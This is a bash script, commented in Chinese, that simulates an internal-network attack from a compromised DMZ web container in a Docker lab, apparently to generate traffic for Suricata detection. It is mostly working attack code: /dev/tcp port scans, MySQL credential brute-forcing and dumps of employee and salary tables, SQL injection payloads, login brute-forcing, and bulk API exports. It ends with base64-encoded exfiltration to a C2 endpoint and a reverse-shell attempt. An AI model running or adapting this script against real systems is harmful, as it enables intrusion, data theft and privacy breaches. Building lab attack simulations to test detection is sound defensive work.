#!/bin/bash
# ============================================================
# 内网攻击模拟脚本
# 假设 Web 服务器已被攻占，从 DMZ 的 web (10.20.0.10) 对内网发起攻击
# 攻击流量经过 int-fw 转发，被 Suricata (东西向) 检测
# ============================================================

ATTACK_LOG="/tmp/attack-internal-$(date +%Y%m%d-%H%M%S).log"
exec > >(tee "$ATTACK_LOG") 2>&1

echo "=========================================="
echo "内网攻击模拟 - $(date)"
echo "攻击源: web (10.20.0.10, DMZ)"
echo "=========================================="

# ---------- 1. Office 网段扫描 ----------
echo ""
echo "========== [1] Office 网段扫描 (10.30.0.0/24) =========="

docker exec -i web bash 2>&1 <<'BASH_EOF'
echo "--- 主机发现 (TCP 端口探测) ---"
for ip in 10.30.0.5 10.30.0.10 10.30.0.20 10.30.0.21 10.30.0.22; do
  alive=0
  for port in 22 80 443 3306 5000 8080; do
    timeout 1 bash -c "echo > /dev/tcp/$ip/$port" 2>/dev/null && { echo "  [UP] $ip (port $port)"; alive=1; break; }
  done
  [ $alive -eq 0 ] && echo "  [DOWN] $ip"
done

echo ""
echo "--- 端口扫描 10.30.0.20 (MySQL) ---"
for port in 22 80 443 3306 5000 8080 6379 27017; do
  timeout 1 bash -c "echo > /dev/tcp/10.30.0.20/$port" 2>/dev/null && echo "  [OPEN] 10.30.0.20:$port" || true
done

echo ""
echo "--- 端口扫描 10.30.0.10 (OA) ---"
for port in 22 80 443 3306 5000 8080 3000 9090; do
  timeout 1 bash -c "echo > /dev/tcp/10.30.0.10/$port" 2>/dev/null && echo "  [OPEN] 10.30.0.10:$port" || true
done
BASH_EOF

# ---------- 2. MySQL 暴力破解与数据窃取 ----------
echo ""
echo "========== [2] MySQL 攻击 (10.30.0.20:3306) =========="

docker exec -i web php 2>&1 <<'PHP_EOF'
<?php
echo "--- MySQL 暴力破解 ---\n";
$creds = [
    ["root","root_password"],
    ["root","password"],
    ["dvwa","dvwa_password"],
    ["oa_user","oa_password"],
    ["admin","admin"]
];
$success = null;
foreach ($creds as $c) {
    try {
        $conn = @new mysqli("10.30.0.20", $c[0], $c[1]);
        if ($conn->connect_error) { echo "  [FAIL] {$c[0]} / {$c[1]}\n"; continue; }
        echo "  [SUCCESS] {$c[0]} / {$c[1]}\n";
        $success = $conn;
        break;
    } catch (\Exception $e) {
        echo "  [FAIL] {$c[0]} / {$c[1]}: {$e->getMessage()}\n";
        continue;
    }
}
if (!$success) { echo "All credentials failed\n"; exit; }

if ($success) {
    $success->select_db("oa");

    echo "\n--- 数据窃取 (oa_user) ---\n";
    $res = $success->query("SELECT COUNT(*) AS c FROM employees");
    if ($res) { $row = $res->fetch_assoc(); echo "  emp_count: {$row['c']}\n"; }
    $res = $success->query("SELECT * FROM employees LIMIT 15");
    if ($res) { while ($r = $res->fetch_assoc()) echo "  " . json_encode($r, JSON_UNESCAPED_UNICODE) . "\n"; }

    $res = $success->query("SELECT COUNT(*) AS c FROM salaries");
    if ($res) { $row = $res->fetch_assoc(); echo "  salaries_count: {$row['c']}\n"; }
    $res = $success->query("SELECT COUNT(*) AS c FROM finance_records");
    if ($res) { $row = $res->fetch_assoc(); echo "  finance_count: {$row['c']}\n"; }

    echo "\n--- 数据库结构侦察 ---\n";
    $res = $success->query("SELECT TABLE_SCHEMA, TABLE_NAME FROM information_schema.tables WHERE TABLE_SCHEMA NOT IN ('mysql','information_schema','performance_schema')");
    if ($res) { while ($r = $res->fetch_assoc()) echo "  {$r['TABLE_SCHEMA']}.{$r['TABLE_NAME']}\n"; }
    $res = $success->query("SELECT user, host FROM mysql.user");
    if ($res) { while ($r = $res->fetch_assoc()) echo "  user: {$r['user']}@{$r['host']}\n"; }

    echo "\n--- 大量数据导出 (触发数据外传检测) ---\n";
    $res = $success->query("SELECT e.name, e.department, s.base_salary + s.bonus AS total FROM employees e JOIN salaries s ON e.id = s.employee_id WHERE s.base_salary + s.bonus > 5000 ORDER BY total DESC");
    if ($res) { $c = 0; while ($res->fetch_assoc()) $c++; echo "  high_salary_export: $c rows\n"; }

    echo "\n--- SELECT * 全表扫描 ---\n";
    $res = $success->query("SELECT * FROM employees");
    if ($res) { $c = 0; while ($res->fetch_assoc()) $c++; echo "  employees rows: $c\n"; }
    $res = $success->query("SELECT * FROM salaries");
    if ($res) { $c = 0; while ($res->fetch_assoc()) $c++; echo "  salaries rows: $c\n"; }

    $success->close();
} else {
    echo "  All credentials failed\n";
}
?>
PHP_EOF

# ---------- 3. OA 系统攻击 ----------
echo ""
echo "========== [3] OA 系统攻击 (10.30.0.10:5000) =========="

docker exec -i web bash 2>&1 <<'BASH_EOF'
echo "--- 信息收集: 接口探测 ---"
for path in /health /api/login /api/employees /api/employees/search /api/salaries /api/finance /api/export /api/admin /api/users; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" --max-time 3 "http://10.30.0.10:5000$path")
  echo "  $path => HTTP $CODE"
done

echo ""
echo "--- 登录暴力破解 ---"
for user in admin oa_user root test; do
  for pass in admin oa_password 123456 password admin123; do
    RESULT=$(curl -s -X POST http://10.30.0.10:5000/api/login \
      -H "Content-Type: application/json" \
      -d "{\"username\":\"$user\",\"password\":\"$pass\"}" --max-time 3 2>/dev/null)
    if echo "$RESULT" | grep -qi "success\|token\|login"; then
      echo "  [LIKELY SUCCESS] $user / $pass"
    fi
  done
done

echo ""
echo "--- SQL 注入探测 ---"
SIZE=$(curl -s "http://10.30.0.10:5000/api/employees/search?keyword=test%27%20OR%20%271%27%3D%271" --max-time 3 2>/dev/null | wc -c)
echo "  payload=[SQLi OR] response=$SIZE bytes"
SIZE=$(curl -s "http://10.30.0.10:5000/api/employees/search?keyword=test%27%20UNION%20SELECT%20NULL,NULL,NULL--" --max-time 3 2>/dev/null | wc -c)
echo "  payload=[SQLi UNION] response=$SIZE bytes"

echo ""
echo "--- 越权访问 ---"
curl -s "http://10.30.0.10:5000/api/salaries" --max-time 3 2>/dev/null | head -c 200
echo ""
curl -s "http://10.30.0.10:5000/api/finance" --max-time 3 2>/dev/null | head -c 200
echo ""

echo ""
echo "--- 大量数据导出 ---"
BYTES=$(curl -s "http://10.30.0.10:5000/api/employees?limit=100000" --max-time 10 2>/dev/null | wc -c)
echo "  bytes exported from employees endpoint: $BYTES"
BYTES=$(curl -s -X POST "http://10.30.0.10:5000/api/export" -H "Content-Type: application/json" \
  -d "{\"table\":\"employees\",\"format\":\"csv\"}" --max-time 10 2>/dev/null | wc -c)
echo "  bytes exported from csv export: $BYTES"
BASH_EOF

# ---------- 4. SOC 方向探测 ----------
echo ""
echo "========== [4] SOC 探测 (10.40.0.0/24) =========="

# 临时添加 web → SOC 的路由（经过 int-fw），使流量被 Suricata 检测
INTFW_DMZ_IP=$(docker exec web ip route | grep 10.30.0.0 | awk '{print $3}')
docker exec web ip route add 10.40.0.0/24 via "$INTFW_DMZ_IP" 2>/dev/null || true
echo "  [*] 临时路由: 10.40.0.0/24 via $INTFW_DMZ_IP"

docker exec -i web bash 2>&1 <<'BASH_EOF'
echo "--- SOC 网段端口探测 ---"
for ip in 10.40.0.10 10.40.0.11 10.40.0.12 10.40.0.13; do
  for port in 9200 9600 5601 55000 1514; do
    timeout 2 bash -c "echo > /dev/tcp/$ip/$port" 2>/dev/null && echo "  [OPEN] $ip:$port" || true
  done
done
BASH_EOF

# ---------- 5. 数据外传 ----------
echo ""
echo "========== [5] 数据外传 =========="

# 用 PHP 从 MySQL 获取数据并 base64 编码
DATA=$(docker exec -i web php <<'PHP_EOF'
<?php
$conn = @new mysqli("10.30.0.20", "oa_user", "oa_password", "oa");
if ($conn->connect_error) { echo ""; exit; }
$res = $conn->query("SELECT name, email, department FROM employees LIMIT 10");
$rows = [];
while ($r = $res->fetch_assoc()) $rows[] = implode(",", array_values($r));
echo base64_encode(implode("\n", $rows));
$conn->close();
?>
PHP_EOF
)

if [ -n "$DATA" ]; then
  echo "  [*] 窃取数据 base64 编码 (前60字符): ${DATA:0:60}..."
  echo ""
  echo "  [*] 通过 HTTP 外传..."
  docker exec web curl -s -o /dev/null -w "  POST to C2: HTTP %{http_code}\n" --max-time 5 \
    -X POST "http://10.10.0.10:9999/exfil" -d "$DATA" 2>/dev/null || echo "  [BLOCKED] HTTP exfil blocked"

  echo ""
  echo "  [*] 尝试打开反向 Shell..."
  docker exec web bash -c 'timeout 3 bash -c "echo > /dev/tcp/10.10.0.10/4444" 2>/dev/null && echo "  [OPEN] Reverse shell to 10.10.0.10:4444" || echo "  [BLOCKED] Reverse shell blocked"'
else
  echo "  [FAIL] 无法获取数据"
fi

echo ""
echo "=========================================="
echo "内网攻击模拟完成 - $(date)"
echo "=========================================="
